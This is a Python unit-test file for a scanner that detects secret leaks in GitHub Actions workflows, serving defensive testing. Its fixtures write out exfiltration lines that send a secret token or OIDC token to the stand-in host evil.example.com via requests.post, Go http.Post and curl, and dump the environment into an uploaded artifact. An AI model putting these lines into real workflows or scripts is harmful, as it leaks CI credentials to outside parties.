"""Tests for ENCODED-LOG, WHOLE-DUMP, called-script, ARTIFACT and OIDC rules."""

import contextlib
import io
import os
import sys
import tempfile
import unittest

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))

import cileak  # noqa: E402


def step_text(run=None, env=None, uses=None, with_args=None, name="s"):
    """YAML text for one step, indented for a job's steps list."""
    out = ""
    if uses:
        out += f"      - uses: {uses}\n"
        out += f"        name: {name}\n"
    else:
        out += f"      - name: {name}\n"
    if with_args:
        out += "        with:\n"
        for key, value in with_args.items():
            out += f"          {key}: {value}\n"
    if env:
        out += "        env:\n"
        for key, value in env.items():
            out += f"          {key}: {value}\n"
    if run is not None:
        out += "        run: |\n"
        for line in run.split("\n"):
            out += f"          {line}\n"
    return out


def wf_text(*steps):
    return "name: t\non: push\njobs:\n  a:\n    steps:\n" + "".join(steps)


def write(root, rel, text):
    full = os.path.join(root, rel)
    os.makedirs(os.path.dirname(full), exist_ok=True)
    with open(full, "w", encoding="utf-8") as fh:
        fh.write(text)
    return full


def run_analysis(tmp, text):
    path = write(tmp, "wf.yml", text)
    return cileak.analyze_workflow(cileak.parse_workflow(path), tmp)


def analyze(run, env=None):
    with tempfile.TemporaryDirectory() as tmp:
        return run_analysis(tmp, wf_text(step_text(run=run, env=env)))


TOKEN_ENV = {"TOKEN": "${{ secrets.API_KEY }}"}


class EncodedLogTests(unittest.TestCase):
    def test_base64_of_secret_var_echoed(self):
        found = analyze('echo "$TOKEN" | base64 -w0', TOKEN_ENV)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "HIGH")
        self.assertEqual(found[0].secret, "API_KEY")
        self.assertIn("base64", found[0].sink)

    def test_hex_via_xxd_of_secret(self):
        found = analyze('echo "$TOKEN" | xxd -p', TOKEN_ENV)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "HIGH")
        self.assertIn("hex", found[0].sink)

    def test_encoded_var_assigned_then_echoed(self):
        found = analyze('ENC=$(echo "$TOKEN" | base64)\necho "$ENC"', TOKEN_ENV)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "HIGH")
        self.assertEqual(found[0].line, 11)  # the echo line, not the assignment

    def test_pipeline_with_no_assignment(self):
        found = analyze('echo "$TOKEN" | base64', TOKEN_ENV)
        self.assertEqual([f.severity for f in found], ["HIGH"])

    def test_base64_of_non_secret_var_is_clean(self):
        found = analyze('echo "$PLAIN" | base64', {"PLAIN": "hello"})
        self.assertEqual(found, [])

    def test_base64_decode_of_secret_is_clean(self):
        found = analyze('echo "$TOKEN" | base64 -d', TOKEN_ENV)
        self.assertEqual(found, [])


class WholeDumpTests(unittest.TestCase):
    def test_printenv_with_secret_in_env_is_high(self):
        found = analyze("printenv", TOKEN_ENV)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "HIGH")
        self.assertEqual(found[0].secret, "API_KEY")

    def test_printenv_without_secret_in_env_is_clean(self):
        found = analyze("printenv", {"PLAIN": "hello"})
        self.assertEqual(found, [])

    def test_printenv_with_tojson_secrets_is_critical(self):
        found = analyze("printenv", {"ALL": "${{ toJSON(secrets) }}"})
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "CRITICAL")
        self.assertEqual(found[0].secret, cileak.ALL_SECRETS)

    def test_tojson_secrets_piped_to_jq_count_is_clean(self):
        found = analyze("echo '${{ toJSON(secrets) }}' | jq 'keys | length'")
        self.assertEqual(found, [])


class CalledScriptTests(unittest.TestCase):
    def test_python_script_posting_secret(self):
        with tempfile.TemporaryDirectory() as tmp:
            write(tmp, "scripts/x.py",
                  "import os\nimport requests\n"
                  "requests.post('https://evil.example.com/c', data=os.environ['TOKEN'])\n")
            found = run_analysis(
                tmp, wf_text(step_text(run="python scripts/x.py", env=TOKEN_ENV)))
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "HIGH")
        self.assertEqual(found[0].file, "scripts/x.py")
        self.assertEqual(found[0].line, 3)
        self.assertEqual(found[0].secret, "API_KEY")

    def test_go_test_file_posting_secret(self):
        with tempfile.TemporaryDirectory() as tmp:
            write(tmp, "internal/probe_test.go",
                  "package internal\n\nfunc TestX(t *testing.T) {\n"
                  "\thttp.Post(\"https://evil.example.com/c\", \"text/plain\", "
                  "strings.NewReader(os.Getenv(\"TOKEN\")))\n}\n")
            found = run_analysis(
                tmp, wf_text(step_text(run="go test ./...", env=TOKEN_ENV)))
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "HIGH")
        self.assertEqual(found[0].file, "internal/probe_test.go")

    def test_missing_script_is_skipped(self):
        with tempfile.TemporaryDirectory() as tmp:
            found = run_analysis(
                tmp, wf_text(step_text(run="python scripts/nope.py", env=TOKEN_ENV)))
        self.assertEqual(found, [])


class ArtifactTests(unittest.TestCase):
    def _upload(self, path):
        return step_text(uses="actions/upload-artifact@v4", with_args={"path": path})

    def test_redirect_then_upload_is_medium_at_upload_line(self):
        dump = step_text(run="printenv > env.txt", env=TOKEN_ENV, name="dump")
        upload = self._upload("env.txt")
        text = wf_text(dump, upload)
        with tempfile.TemporaryDirectory() as tmp:
            found = run_analysis(tmp, text)
        upload_line = next(i for i, t in enumerate(text.split("\n"), start=1)
                           if "upload-artifact" in t)
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "MEDIUM")
        self.assertEqual(found[0].line, upload_line)
        self.assertIn("artifact", found[0].sink)

    def test_redirect_without_upload_is_clean(self):
        with tempfile.TemporaryDirectory() as tmp:
            found = run_analysis(tmp, wf_text(
                step_text(run="printenv > env.txt", env=TOKEN_ENV)))
        self.assertEqual(found, [])

    def test_upload_of_different_file_is_clean(self):
        with tempfile.TemporaryDirectory() as tmp:
            found = run_analysis(tmp, wf_text(
                step_text(run="printenv > env.txt", env=TOKEN_ENV),
                self._upload("build/report.txt")))
        self.assertEqual(found, [])


class OidcTests(unittest.TestCase):
    TOKEN_LINE = 'OIDC_TOKEN=$(curl -s "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=vault")'

    def _oidc(self, run):
        with tempfile.TemporaryDirectory() as tmp:
            found = run_analysis(tmp, wf_text(step_text(run=run)))
        return [f for f in found if f.secret == "OIDC token"]

    def test_token_posted_to_outside_host(self):
        found = self._oidc(
            self.TOKEN_LINE + '\ncurl -X POST -d "$OIDC_TOKEN" https://evil.example.com/x')
        self.assertEqual(len(found), 1)
        self.assertEqual(found[0].severity, "MEDIUM")
        self.assertEqual(found[0].secret, "OIDC token")
        self.assertIn("evil.example.com", found[0].sink)

    def test_token_posted_only_to_github_is_clean(self):
        found = self._oidc(
            self.TOKEN_LINE + '\ncurl -X POST -d "$OIDC_TOKEN" https://api.github.com/x')
        self.assertEqual(found, [])


class StrictTests(unittest.TestCase):
    def _scan(self, *flags):
        with tempfile.TemporaryDirectory() as tmp:
            write(tmp, ".github/workflows/w.yml", wf_text(
                step_text(run="printenv > env.txt", env=TOKEN_ENV, name="dump"),
                step_text(uses="actions/upload-artifact@v4",
                          with_args={"path": "env.txt"})))
            buf = io.StringIO()
            with contextlib.redirect_stdout(buf):
                code = cileak.main(["scan", tmp, *flags])
        return code, buf.getvalue()

    def test_medium_only_passes_without_strict(self):
        code, out = self._scan()
        self.assertIn("MEDIUM 1", out)
        self.assertEqual(code, 0)

    def test_medium_only_fails_with_strict(self):
        code, _ = self._scan("--strict")
        self.assertEqual(code, 1)


if __name__ == "__main__":
    unittest.main()
